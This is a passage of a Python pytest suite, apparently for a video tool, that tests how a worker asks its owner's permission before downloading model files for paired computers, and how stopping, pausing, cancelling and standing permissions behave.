    path = tmp_path / "parts.json"
    parts.keep(path)
    key = parts.request([MODEL], "one")["key"]
    if answer == "expired":
        parts.expires = time.monotonic()
    elif answer == "wrong":
        key += "0"
    elif answer == "declined":
        parts.decide(key, False)
    elif answer == "cancelled":
        parts.cancel("one")
    elif answer == "empty":
        key = ""
    shared.preparation = parts
    shared.pairing.files = Mock()
    sharing = Mock(worker=shared, pairing=shared.pairing)
    monkeypatch.setattr(worker, "_terminal_firewall", Mock(return_value=Mock()))
    monkeypatch.setattr(worker.Sharing, "start", Mock(return_value=sharing))
    monkeypatch.setattr(worker.mesh, "Keeper", Mock())
    monkeypatch.setattr(worker.sys, "stdin", io.StringIO(f"always {key}\n"))
    monkeypatch.setattr(models, "fetch", Mock())
    assert worker.main(["share", "--host", "127.0.0.1"]) == 0
    if answer == "allowed":
        finish(parts)
    assert parts.standing() == path.exists() == (answer == "allowed")
    if answer != "allowed":
        assert "no longer waiting" in capsys.readouterr().out
        models.fetch.assert_not_called()


def test_allowed_once_is_enough_to_try_again(parts, shared, monkeypatch):
    fetch = Mock(side_effect=RushesError("stage_failed", "the line broke"))
    monkeypatch.setattr(models, "fetch", fetch)
    lines = []
    parts.notify = lines.append
    job = parts.request([MODEL], "one")
    assert job["state"] == "waiting" and not fetch.called
    parts.decide(job["key"], True)
    assert until(parts, "failed")["message"] == readiness.SAY["failed"]
    assert readiness.remote_report(parts.report("one"))["job"]["ids"] == [MODEL]
    assert "job" not in parts.report("two")
    parts.last.clear()
    lines.clear()
    retry = parts.request([MODEL], "one")  # the same again: no second question
    assert retry["key"] != job["key"] and any(f"stop {retry['key']}" in line for line in lines)
    until(parts, "failed")
    assert fetch.call_count == 2
    parts.last.clear()
    assert parts.request([MODEL], "two")["state"] == "waiting", "another computer has to ask"
    parts.decide(parts.job["key"], False)
    parts.last.clear()
    with pytest.raises(ValueError, match="ten minutes"):  # Not now is an answer
        parts.request([MODEL], "two")
    parts.cancel()  # sharing ends: what was allowed one by one ends too
    parts.last.clear()
    assert parts.request([MODEL], "one")["state"] == "waiting" and fetch.call_count == 2


def test_the_owner_allows_all_paired_computers_once(parts, shared, tmp_path, monkeypatch):
    monkeypatch.setattr(models, "fetch", Mock())
    f = tmp_path / "parts.json"
    parts.keep(f)
    assert not parts.automatic
    parts.allow_all(True)

    def restarted():
        again = readiness.Preparation(shared)
        again.keep(f)
        return again

    again = restarted()
    assert again.automatic
    again.request([MODEL], "one")
    assert until(again, "done")
    again.allow_all(False)
    assert not restarted().automatic and not f.exists()
    again.allow_all(True)
    shared.ids.clear()  # every pair was removed: whoever is paired next asks first
    assert not restarted().automatic
    shared.ids.append("three")
    assert not restarted().automatic
    shared.ids[:] = ["one"]
    again.allow_all(True)
    shared.ids[:] = ["one", "two"]  # joined while it was on
    assert again.standing()
    shared.ids[:] = ["two"]
    assert again.standing() and restarted().automatic
    shared.ids[:] = []
    shared.ids[:] = ["new"]  # the last one was removed and another one paired, all while sharing stayed on
    again.last.clear()
    assert again.request([MODEL], "new")["state"] == "waiting" and not again.automatic and not f.exists()
    f.write_text('{"allow": "yes"}')
    assert not restarted().automatic, "only the owner's own yes counts"


def test_a_choice_that_cannot_be_saved_is_said(parts, shared, tmp_path, monkeypatch):
    parts.keep(tmp_path / "parts.json")
    monkeypatch.setattr(lan, "_write_private", Mock(side_effect=OSError(errno.ENOSPC, "No space left")))
    with pytest.raises(readiness.Refused, match="could not be saved"):
        parts.allow_all(True)


def test_an_edit_that_starts_during_the_pause_comes_first(parts, shared, upstream, monkeypatch):
    room = [10**10]
    monkeypatch.setattr(readiness, "available", lambda *_: room[0])
    parts.allow_all(True)
    fetch = models.fetch
    monkeypatch.setattr(models, "fetch", Mock(side_effect=OSError(errno.ENOSPC, "full")))
    parts.request([MODEL], "one")
    until(parts, "paused")
    shared.running = 1
    monkeypatch.setattr(models, "fetch", fetch)
    for _ in range(300):
        if parts.job["message"] == readiness.AFTER:
            break
        time.sleep(0.01)
    assert parts.job["state"] == "paused" and parts.job["message"] == readiness.AFTER
    shared.running = 0
    assert until(parts, "done", "failed")["state"] == "done"


# ---------------------------------------------------------------------------------------------- in a terminal
def test_the_terminal_downloads_everything_with_one_answer(parts, upstream, monkeypatch, capsys):
    from rushes import cli

    monkeypatch.setattr(readiness, "installed", lambda module: True)
    monkeypatch.setattr(readiness, "speech_cached", lambda: True)
    monkeypatch.setattr(readiness.time, "sleep", lambda s, real=time.sleep: real(min(s, 0.02)))
    wanted = []
    fetch = models.fetch
    monkeypatch.setattr(
        models, "fetch", lambda mid, progress: (wanted.append(mid), fetch(mid, progress=progress) if mid == MODEL else None)
    )
    for argv, typed in ((["--json"], "n\n"), ([], "s\ny\nn\n"), ([], "y\n"), (["--yes"], "")):
        wanted.clear()
        monkeypatch.setattr("sys.stdin", io.StringIO(typed))
        assert cli.main(["worker", "prepare", "local", *argv]) == 0
        out = capsys.readouterr()
        many = {"n\n": 0, "s\ny\nn\n": 1}.get(typed, 2)
        assert min(len(wanted), 2) == many or (many == 2 and wanted), (typed, wanted)
        if typed == "n\n":
            assert "Separates you from the background" in out.err and "Download everything that is missing" in out.err
    assert models.model_path(MODEL).read_bytes() == CONTENT


def test_the_owner_can_stop_a_download_and_is_left_in_peace(parts, shared, monkeypatch):
    going = threading.Event()

    def fetch(mid, progress):
        while True:
            going.set()
            progress(mid, "f", 1, 2)
            time.sleep(0.01)

    monkeypatch.setattr(models, "fetch", fetch)
    key = parts.request([MODEL], "one")["key"]
    parts.decide(key, True)
    assert going.wait(5)
    with pytest.raises(ValueError):
        parts.stop("another")
    parts.stop(key)
    assert until(parts, "failed")["message"] == readiness.SAY["ended"]
    parts.last.clear()
    with pytest.raises(ValueError, match="ten minutes"):
        parts.request([MODEL], "one")
    parts.last.clear()
    assert parts.request([MODEL], "two")["state"] == "waiting"  # another device may ask


def test_a_paired_app_without_the_graphics_filters_is_described(parts, peer):
    part = {"id": "pytorch", "finish": True, "size": 2 * 10**9, "licence": "BSD"}
    task = {"id": "skin/torch", "state": "missing", "missing": ["pytorch"]}
    peer.return_value = _answer(state="done", message="", done=1, total=1) | {"method": "menu", "parts": [part], "tasks": [task]}
    said = readiness.describe({"one": readiness.check("one", parts)})
    assert "Smooths skin and blurs the background on the graphics card (Graphics filters) · 2.0 GB" in said


def test_pairing_in_a_terminal_says_what_both_can_do(parts, monkeypatch, capsys):
    from rushes import cli

    text = {"one": "Ready to help. It can smooth skin.", "local": "Not ready yet."}
    seen = lambda wid, local: {"summary": {"text": text[wid]}, "parts": [{"download": wid == "local"}]}
    monkeypatch.setattr(workers, "pair", lambda *a: {"id": "one", "url": "https://192.0.2.1:8792", "link": "x", "reached": True})
    monkeypatch.setattr(readiness, "check", seen)
    assert cli.main(["worker", "pair", "192.0.2.1", "--code", "123456"]) == 0
    said = capsys.readouterr().out
    assert "That device: Ready to help. It can smooth skin.\n" in said
    assert "This device: Not ready yet. rushes worker prepare local" in said


def test_stop_is_heard_while_another_program_fetches_the_same(parts, upstream):
    with models._one_at_a_time(MODEL):  # `rushes models fetch` in a terminal
        parts.request([MODEL])
        time.sleep(0.05)
        parts.cancel()
        assert until(parts, "failed")["message"] == "Download cancelled."
    assert upstream == []


def test_stop_leaves_what_another_download_goes_on_from(parts, shared, monkeypatch):
    f = models._files(models._entry(MODEL, None))[0]
    part = f.with_name(f.name + ".part")

    def full(mid, progress):
        f.parent.mkdir(parents=True, exist_ok=True)
        part.write_bytes(b"xyz")
        raise OSError(errno.ENOSPC, "full")

    monkeypatch.setattr(models, "fetch", full)
    mine = readiness.Preparation()
    mine.request([MODEL])
    until(mine, "paused")
    parts.allow_all(True)
    parts.request([MODEL], "one")
    until(parts, "paused")
    parts.cancel("one")
    until(parts, "failed")
    time.sleep(0.1)
    assert part.is_file() and part.read_bytes() == b"xyz", (mine.job, parts.job)
    mine.cancel()
    until(mine, "failed")
    gone_within(lambda: not part.exists())


def test_the_standing_permission_and_a_file_that_cannot_be_read(parts, shared, tmp_path, monkeypatch):
    shared.ids.clear()
    parts.keep(tmp_path / "parts.json")
    parts.allow_all(True)
    assert parts.standing(), "switched on before the first device is paired"
    shared.ids.append("one")
    assert parts.standing() and json.loads((tmp_path / "parts.json").read_text())["pairs"] == ["one"]
    with monkeypatch.context() as m:  # Windows: another program holds pairs.json open for a moment
        m.setattr(lan, "read_doc", Mock(side_effect=PermissionError("in use")))
        m.setattr(shared.pairing, "pairs", list)
        assert parts.standing()
    assert parts.standing() and (tmp_path / "parts.json").exists()


def test_stop_holds_with_the_standing_permission_too(parts, shared, monkeypatch):
    monkeypatch.setattr(models, "fetch", Mock(side_effect=OSError(errno.ENOSPC, "full")))
    lines = []
    parts.notify = lines.append
    parts.allow_all(True)
    key = parts.request([MODEL], "one")["key"]
    until(parts, "paused")
    assert any(f"stop {key}" in line and "one" in line for line in lines)
    parts.stop(key)
    until(parts, "failed")
    parts.last.clear()
    with pytest.raises(ValueError, match="ten minutes"):
        parts.request([MODEL], "one")
    parts.allow_all(True)  # the owner's newer word
    parts.last.clear()
    assert parts.request([MODEL], "one")["state"] == "downloading"
    parts.cancel()
    until(parts, "failed")


def test_face_model_download_with_runtime(parts, monkeypatch):
    monkeypatch.setattr(readiness, "installed", lambda module: module == "onnxruntime")
    report = parts.report()
    assert any(p["id"] == "yunet" and p["download"] for p in report["parts"])
    assert any(t["missing"] == ["yunet"] for t in report["tasks"])


def test_caption_fonts_are_optional_local_parts(parts):
    here = {p["id"]: p for p in readiness.inventory(True)["parts"]}
    assert here["noto-hi"]["licence"] == "OFL-1.1" and here["noto-hi"]["download"]
    assert "Devanagari" in here["noto-hi"]["name"]
    assert not any(p["id"].startswith("noto-") for p in readiness.inventory(False)["parts"])


@pytest.mark.parametrize("cancel", [True, False])
def test_studio_pause(parts, tmp_path, monkeypatch, cancel):
    from .test_serve_api import AUTH, make_client

    client = make_client(tmp_path)
    path = "/api/workers/local/readiness"
    sent, more, released = threading.Event(), threading.Event(), threading.Event()
    calls = []

    def fetch(mid, progress):
        calls.append(mid)
        if len(calls) == 1:
            progress(mid, "file", 7, 20)
            sent.set()
            assert more.wait(4)
            try:
                progress(mid, "file", 10, 20)
            finally:
                released.set()
        else:
            progress(mid, "file", 20, 20)

    def change(body):
        response = client.post(path, json=body, headers=AUTH)
        assert response.status_code == 200
        return response.json()["data"]["job"]

    monkeypatch.setattr(models, "fetch", fetch)
    assert client.post(path, json={"pause": "false"}, headers=AUTH).status_code == 400
    assert client.post("/api/workers/other/readiness", json={"pause": True}, headers=AUTH).status_code == 400
    assert change({"ids": [MODEL]})["state"] == "downloading"
    assert sent.wait(3)
    job = change({"pause": True})
    assert job["manual"] and job["state"] == "paused" and job["done"] == 7
    more.set()
    assert released.wait(3)
    assert client.get(path, headers=AUTH).json()["data"]["job"]["manual"]
    change({"stop": True} if cancel else {"pause": False})
    for _ in range(80):
        job = client.get(path, headers=AUTH).json()["data"]["job"]
        if job["state"] in {"done", "cancelled"}:
            break
        time.sleep(0.02)
    assert job["state"] == ("cancelled" if cancel else "done")
    assert calls == [MODEL] * (1 if cancel else 2)
